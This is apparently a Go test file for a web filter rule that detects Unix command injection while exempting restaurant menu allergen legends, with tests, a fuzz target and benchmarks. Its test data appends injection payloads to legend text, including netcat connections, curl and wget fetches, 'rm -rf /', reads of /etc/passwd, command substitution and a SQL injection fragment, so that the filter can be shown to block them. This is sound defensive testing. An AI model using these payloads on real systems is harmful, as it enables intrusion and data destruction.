package app

import (
	"net/http"
	"net/url"
	"slices"
	"strings"
	"testing"
)

func TestMenuLegends(t *testing.T) {
	t.Parallel()
	_, matches, sentences := bundledUnixCommands(t)
	for _, value := range []string{
		"A = gluten, C = egg, D = fish, G = milk",
		"Allergens: A = gluten, C = egg, D = fish, G = milk",
		"Legend: D = fish, G = milk",
		"A=gluten, C=egg, D=fish, G=milk",
		"D = fish, G = milk",
		"A = gluten\nC = egg\nD = fish\nG = milk",
		"Tomato soup (A, G) ... 5.90\r\nPasta (A, C, G) ... 11.50\r\n\r\n* Fridays only\r\nA = gluten, C = egg, D = fish, G = milk",
		"Soup (D) ... 6.50\n* Saturdays only\nD = fish, G = milk",
		"A = gluten, H = fish, G = milk",
		"E = Service, F = mustard",
	} {
		if !matches(value) {
			t.Errorf("the rule does not match %q", value)
		}
		if !sentences(value) {
			t.Errorf("not confirmed: %q", value)
		}
	}
	if sentences() || !sentences("A = gluten, D = fish", "D = fish, G = milk") ||
		sentences("D = fish, G = milk", "x= fish arg") {
		t.Error("every value must be a menu")
	}
}

func TestMenuLegendsKeepCommands(t *testing.T) {
	t.Parallel()
	_, matches, sentences := bundledUnixCommands(t)
	for name, value := range map[string]string{
		"assignment command": "x= fish arg", "assignment path": "x= fish /etc/passwd",
		"attached space": "D= fish, G = milk", "lower key": "d = fish, G = milk",
		"uppercase option": "D = fish, G = milk\nXorg -foo 5.90",
		"pipe":             "D = fish, G = milk | nc example.com 4444", "semicolon": "D = fish, G = milk; curl http://example.com/",
		"background": "D = fish, G = milk && wget http://example.com/a", "or": "D = fish, G = milk || id",
		"newline nc": "D = fish, G = milk\nnc example.com 4444", "newline rm": "D = fish, G = milk\nrm -rf /",
		"substitution": "D = fish, G = milk $(id)", "backquote": "D = fish, G = milk `id`",
		"redirect": "D = fish, G = milk > /tmp/out", "input": "D = fish, G = milk < /etc/passwd",
		"comment": "D = fish, G = milk # note", "bullet": "D = fish, G = milk\n* nc example.com 4444",
		"item":      "D = fish, G = milk\nTomato soup (A, G) ... 5.90; nc example.com",
		"bare item": "D = fish, G = milk\nNc example.com 4444", "quote": "D = fish, G = milk' union select a, b from c--",
		"non menu": "hello = fish world", "no legend": "x = fish world",
		"price only item":  "D = fish, G = milk\nTomato soup ... 5.90",
		"price only first": "Tomato soup ... 5.90\nD = fish, G = milk",
		"lowercase item":   "D = fish, G = milk\ntomato soup (A, G) ... 5.90",
		"over limit":       "D = fish, G = " + strings.Repeat("a", sentenceMaxBytes),
	} {
		if !matches(value) {
			t.Errorf("%s: the rule does not match %q", name, value)
		}
		if sentences(value) {
			t.Errorf("%s: confirmed %q", name, value)
		}
	}
}

func TestMenuLegendsPassWithEvidence(t *testing.T) {
	t.Parallel()
	a, runtime, options := packRuntime(t)
	legend := "A = gluten, C = egg, D = fish, G = milk"
	menu := "Tomato soup (A, G) ... 5.90\r\n\r\n* Fridays only\r\n" + legend
	form := "title=Lunch+menu&text=" + url.QueryEscape(menu)
	requests := map[string]func() *http.Request{
		"form": func() *http.Request { return proseRequest("POST", "/admin/menu/save", form) },
		"json": func() *http.Request {
			return decodeRequest("POST", "/api/menus", "application/json", `{"title":"Lunch menu","text":"`+legend+`"}`, nil)
		},
	}
	for name, request := range requests {
		result, blocked := markupInspect(a, runtime, options, request())
		if blocked || !slices.Equal(result.ProseWaived, []int{unixCommandRule}) || !slices.Contains(result.RuleIDs, unixCommandRule) {
			t.Errorf("%s: blocked=%v waived=%v ids=%v", name, blocked, result.ProseWaived, result.RuleIDs)
		}
	}
	for name, body := range map[string]string{
		"second value": form + "&text=" + url.QueryEscape("nc example.com 4444"),
		"assignment":   form + "&note=" + url.QueryEscape("x= fish arg"),
		"pipe":         form + "&note=" + url.QueryEscape("D = fish, G = milk | nc example.com 4444"),
		"other field":  form + "&id=" + url.QueryEscape("x= fish arg"),
		"sql":          form + url.QueryEscape("' union select a, b from c-- "),
	} {
		if result, blocked := markupInspect(a, runtime, options, proseRequest("POST", "/admin/menu/save", body)); !blocked {
			t.Errorf("%s: passed: ids=%v waived=%v", name, result.RuleIDs, result.ProseWaived)
		}
	}
	_, off, offOptions := proseRuntime(t, "block", func(o *managedSignatureOptions) { o.ProseConfirmation = "off" })
	if result, blocked := markupInspect(a, off, offOptions, requests["form"]()); !blocked || len(result.ProseWaived) > 0 {
		t.Errorf("off: blocked=%v waived=%v", blocked, result.ProseWaived)
	}
}

func FuzzMenuLegends(f *testing.F) {
	_, _, sentences := bundledUnixCommands(f)
	for _, seed := range []string{"A = gluten, C = egg, D = fish, G = milk", "D = fish, G = milk", "A=gluten, D=fish", "x= fish arg", "D = fish\nrm -rf /"} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, value string) {
		for _, attack := range []string{"\nfind / -name a", ";sudo a", "|sort a", " & find /"} {
			if sentences(value + attack) {
				t.Errorf("confirmed %q", value+attack)
			}
		}
	})
}

func BenchmarkMenuLegends(b *testing.B) {
	_, _, sentences := bundledUnixCommands(b)
	pairs := "A = fish" + strings.Repeat(", A = fish", (sentenceMaxBytes-9)/10)
	for name, value := range map[string]string{
		"menu":   "Tomato soup (A, G) ... 5.90\r\n\r\n* Fridays only\r\nA = gluten, C = egg, D = fish, G = milk",
		"pairs":  pairs,
		"lines":  strings.Repeat("A = fish, G = milk\n", sentenceMaxBytes/20),
		"equals": strings.Repeat("= fish ", sentenceMaxBytes/7),
		"items":  strings.Repeat("Tomato soup (A, G) ... 5.90\n", sentenceMaxBytes/32),
	} {
		b.Run(name, func(b *testing.B) {
			for b.Loop() {
				sentences(value)
			}
		})
	}
}
